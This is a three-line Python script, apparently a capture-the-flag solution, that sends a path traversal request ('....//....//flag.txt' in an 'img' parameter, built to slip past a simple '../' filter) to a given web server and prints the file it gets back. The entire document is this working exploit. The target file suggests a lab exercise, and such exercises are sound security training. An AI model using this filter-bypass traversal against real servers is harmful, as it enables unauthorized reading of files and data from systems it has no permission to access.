import sys,urllib.request
b=sys.argv[1].rstrip('/')
print(urllib.request.urlopen(b+"/member?img=....//....//flag.txt").read().decode(),file=sys.stderr)
